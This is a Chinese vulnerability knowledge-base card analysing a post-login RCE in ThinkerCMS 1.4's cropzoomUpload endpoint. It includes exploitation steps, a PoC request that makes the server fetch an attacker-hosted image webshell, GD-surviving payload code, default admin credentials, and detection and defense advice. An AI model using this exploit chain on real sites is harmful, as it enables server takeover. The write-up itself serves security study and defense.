---
id: web-php-rce-thinkercms-cropzoomupload-imagesource-pathinfo-gd-webshell
title: ThinkerCMS 1.4 后台 cropzoomUpload 图片裁剪任意代码执行：imageSource 的 URL path 经 pathinfo 拼出 _crop.php 落盘路径，?1.jpg 骗过 GD 加载函数后缀判断，jpg_payload 生成的图片马扛过 GD 重编码 getshell
type: scenario
domain: web
path: web/php/rce
technique: thinkercms-cropzoomupload-imagesource-pathinfo-gd-webshell
tags:
- php
- thinkercms
- cms
- file-write
- image-shell
- gd
- jpg-payload
- webshell
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-22'
updated: '2026-12-22'
affected_versions: ThinkerCMS 1.4（原文标注为最新版）
verification:
  verified_by: verifier-V1510
  verified_at: '2026-12-22T06:32:45+08:00'
  notes: 已对照原文核对：cropzoomUpload 源码逻辑（imageSource 取 GD 加载函数后缀、parse_url/pathinfo 拼 _crop.php 落盘路径）、?1.jpg 绕过与 jpg_payload 过 GD 重编码算法及 POST 参数均与原文一致；登录态与短标签前提原文已写明；12 张外链图未本地化，卡片不依赖图内细节；affected_versions 依原文「ThinkerCMS1.4（最新版）…导致存在任意代码执行漏洞」保留
url: /docs/web/php/rce/web-php-rce-thinkercms-cropzoomupload-imagesource-pathinfo-gd-webshell/
draft: false
kb_aliases:
- ThinkerCMS 后台任意代码执行
- ThinkerPHP cropzoomUpload
- InputController.class.php 代码执行
- imageSource pathinfo webshell
- ?1.jpg 后缀绕过
- jpg_payload GD 重编码存活
- cropzoomUpload 图片裁剪 getshell
---

## 一句话结论

ThinkerCMS 1.4（ThinkerPHP，基于 ThinkPHP 3.2）的后台图片裁剪接口 `Plug/Input/cropzoomUpload` 把 `$_POST["imageSource"]` 的 URL path 交给 `pathinfo()`，用 `$pathinfo['filename'].'_crop.'.$pathinfo['extension']` 拼出写盘路径并 `file_put_contents($file_path, $img)`；攻击者把 `imageSource` 写成 `http://<attacker>/payload_faith.php?1.jpg`——末尾 `?1.jpg` 让 `end(explode(".", ...))` 取到 `jpg`（GD 加载函数按 jpg 处理），而 `parse_url()["path"]` 经 `pathinfo` 得到扩展名 `php`——再配合 `jpg_payload.php` 生成的、经 GD 重编码后仍保留 PHP 语句的图片马，即可在 Web 根目录写出 `payload_faith_crop.php` 并 getshell。

## 原理

- **入口与登录要求**：`Modules/Plug/Controller/InputController.class.php` 的 `cropzoomUpload()`（第 67 行附近）开头 `if(session("userinfo")==NULL) E('没有登陆！')`，需后台登录态；原文用后台弱口令 `admin/admin888` 登录后发送请求。
- **后缀决定 GD 加载函数**：`$ext = end(explode(".", $_POST["imageSource"])); $function = returnCorrectFunction($ext); $image = $function($_POST["imageSource"]);`（`Modules/Plug/Common/cropzoom.php`）。`returnCorrectFunction` 对 `png/jpeg/jpg/gif` 分别返回 `imagecreatefrompng/imagecreatefromjpeg/imagecreatefromgif`；`parseImage($ext,$img)` 再按同后缀输出 `imagepng/imagejpeg/imagegif`。因此 `imageSource` 的最后一个 `.` 之后必须是图片后缀，否则 `$function` 为空会报错终止。
- **落盘路径来自 pathinfo**：若 `filter_var($_POST["imageSource"], FILTER_VALIDATE_URL)` 为真，先 `parse_url($_POST["imageSource"])` 取 `path` 再 `pathinfo($path)`；否则直接 `pathinfo($_POST["imageSource"])`。随后 `$file_name = $pathinfo['filename'].'_crop.'.$pathinfo['extension']; $file_path = '.'.$pathinfo['dirname'].'/'.$file_name; file_put_contents($file_path, $img);`（写入内容 `$img` 是 `ob_start(); parseImage($ext,$selector); ... ob_get_contents()` 得到的 GD 重编码图片字节）。
- **同一 URL 两种后缀的差异（绕过点）**：`end(explode(".", ...))` 看的是整串最后一个 `.` 之后，而 `pathinfo` 看的是 `parse_url` 后的 `path`（已去掉 `?query`）。`imageSource=http://<attacker>/payload_faith.php?1.jpg` 时：`end(explode("."))` 得 `jpg`（有 `imagecreatefromjpeg`/`imagejpeg`），`path` 为 `/payload_faith.php`、`pathinfo` 的 `extension` 为 `php` → 落盘 `./payload_faith_crop.php`（`dirname` 为 `/`，位于站点根目录），URL 直接可访问执行。
- **GD 重编码会破坏普通图片马**：写盘内容不是原图，而是 GD 解码后重新编码的字节，普通“图片尾拼 `<?php ...?>`”会被丢弃。文章用 `jpg_payload.php`（Black2Fan 算法，注释引用 idontplaydarts 的 PNG IDAT 编码思路）：在 JPEG 的 SOS（0xDA）扫描数据前插入 `$miniPayload = "<?echo'<?phpinfo();?>';?>"` 与 `$pad` 个 `\0`，用 `set_error_handler` 捕获 `N extraneous bytes before marker` 读出多余字节数并按 `$nullbytePayloadSize + $imageStreamSize - $extraBytes` 调整截断，`pad=0..1023` 循环直到 `imagecreatefromjpeg` 仍能解析且重编码后仍保留 payload，成功时输出 `payload_<name>` 并 `die('Success!')`。
- **短标签前提**：原文强调目标（及生成环境）需为 php-web 环境并开启短标签（`short_open_tag=On`），因为 mini payload 使用 `<?echo ...;?>` 形式；访问写出的文件时 PHP 解析到图片中的 PHP 语句并执行（文章用 `phpinfo()` 验证）。

## 触发条件

- 目标为 ThinkerCMS 1.4（ThinkerPHP，原文标注最新版），基于 ThinkPHP 3.2。
- 已取得后台登录态（`session("userinfo")` 非空；原文通过后台弱口令 `admin/admin888` 登录）。
- PHP 启用 GD 扩展，`allow_url_fopen` 允许 `imagecreatefromjpeg()` 直接读取远程 http URL。
- 站点工作目录（通常 Web 根）可写，落盘 `./<filename>_crop.php` 可被 Web 访问并由 PHP 解析。
- PHP 开启短标签（`short_open_tag=On`），否则文中的 mini payload 不生效。
- 攻击者能自己托管生成好的图片马（文章放到自建 VPS 的 php-web 环境）。

## 利用步骤

1. 用后台账号登录（原文为弱口令 `admin/admin888`），取得带登录态的 Cookie（如 `PHPSESSID`）。
2. 准备能在 GD 重编码后存活的图片：先把一张较大的 jpg 经过 GD 处理（上传并取回处理结果，如 `x.jpg`），在本地 php-gd 环境执行 `php jpg_payload.php x.jpg`（脚本内 `$miniPayload` 为 `<?echo'<?phpinfo();?>';?>`），输出 `payload_<name>`（原文示例 `payload_faith.php`）。
3. 把生成好的图片马放到自己的 VPS Web 目录（`http://<attacker>/payload_faith.php`）。
4. 携带后台 Cookie 向裁剪接口发送 POST（参数按原图尺寸补齐，原文示例 `viewPortW=500&viewPortH=334&imageW=500&imageH=334`）：

```http
POST /Plug/Input/cropzoomUpload.html HTTP/1.1
Host: <target>
Cookie: PHPSESSID=<admin-session>
Content-Type: application/x-www-form-urlencoded

viewPortW=500&viewPortH=334&imageX=0&imageY=0&imageRotate=0&imageW=500&imageH=334&imageSource=http://<attacker>/payload_faith.php?1.jpg&selectorX=0&selectorY=0&selectorW=500&selectorH=334
```

5. 服务端 `end(explode(".", imageSource))` 得到 `jpg` → 用 `imagecreatefromjpeg()` 拉取远程图并走 GD 裁剪；`parse_url(path)` 得到 `/payload_faith.php` → `pathinfo` 得到 filename `payload_faith`、extension `php` → `file_put_contents('./payload_faith_crop.php', $img)`。
6. 访问 `http://<target>/payload_faith_crop.php` 验证代码执行（文章以 `phpinfo()` 验证）；把 `$miniPayload` 换成命令执行语句即可进一步 getshell。
7. 注意：若图片未被 GD 识别或参数尺寸不匹配会报错；文章建议图片找大一点、shell 语句越短成功率越高，一张图不行就换一张。

## PoC

```http
POST /Plug/Input/cropzoomUpload.html HTTP/1.1
Host: <target>
Cookie: PHPSESSID=<admin-session>
Content-Type: application/x-www-form-urlencoded

viewPortW=500&viewPortH=334&imageX=0&imageY=0&imageRotate=0&imageW=500&imageH=334&imageSource=http://<attacker>/payload_faith.php?1.jpg&selectorX=0&selectorY=0&selectorW=500&selectorH=334
```

`jpg_payload.php` 核心行（原文完整脚本较长）：

```php
$miniPayload = "<?echo'<?phpinfo();?>';?>";
// ...
$outStreamTmp = substr($outStream, 0, $startPos) . $miniPayload .
                str_repeat("\0", $nullbytePayloadSize) . substr($outStream, $startPos);
// pad 0..1024 循环；checkImage('payload_'.$argv[1], $outStream) 成功即 die('Success!')
```

落盘文件名由 `$pathinfo['filename'].'_crop.'.$pathinfo['extension']` 决定：URL path `/payload_faith.php` → `./payload_faith_crop.php`。

## 变体与关联

- 同一底层原语（GD 重编码存活 JPEG 图片马）见 [[web-generic-file-upload-image-render-payload-survival]]（PNG/GIF/JPEG 二次渲染存活通用卡）与 [[web-generic-file-upload-cutimage-gd-reencode-jpeg-payload-webshell]]（CmsEasy cut_image 经 FTP 拉图 + 客户端后缀可控落 `.php`）；本卡的差异是 CMS 后台裁剪接口用 `imageSource` 的 `pathinfo` 直接拼出写盘路径，并用 `?1.jpg` 让 `end(explode())` 与 `parse_url`/`pathinfo` 对同一 URL 得出不同后缀。
- 同型“远程图片 URL 由服务端拉取 + pathinfo 决定落盘后缀”的任意文件写入见 [[web-generic-file-upload-baijiacms-fetch-net-file-upload-arbitrary-extension]]；本卡在此基础上叠加了 GD 重编码存活要求。
- 变体：任何“用 `explode('.')` 取路径末段后缀做图片校验、却用 `parse_url`/`pathinfo` 或 `basename` 建落盘文件名”的接口都可尝试 `?x.jpg` 查询串；也可用等价脚本/工具重新生成 GD 存活 JPEG 载荷。
- 边界：必须登录后台；`allow_url_fopen` 关闭、GD 未启用或短标签关闭时该链不可用；`$pathinfo['dirname']` 来自攻击者 URL 的 path，落盘子目录会随 URL 目录变化（原文只演示根目录）。

## 检测与防御

- 检测：裁剪/图片接口的 `imageSource` 出现 `?` 且 query 为 `.jpg/.png` 形式或指向外部域名；Web 日志与出站流量显示服务端拉取外部图片；Web 根目录出现 `*_crop.php` 新文件；访问 `*_crop.php` 返回 phpinfo/异常输出。
- 防御：落盘文件名与扩展名由服务端白名单生成，不使用 `pathinfo($_POST[...])` 拼路径；`imageSource` 只接受站内上传后的相对路径或受信域名白名单，禁止任意外部 URL；关闭 `allow_url_fopen` 或限制 GD 远程加载；`short_open_tag=Off`；后台强口令与来源限制；写入前对内容做 PHP 标签扫描并确保上传目录/可写目录禁止脚本解析。
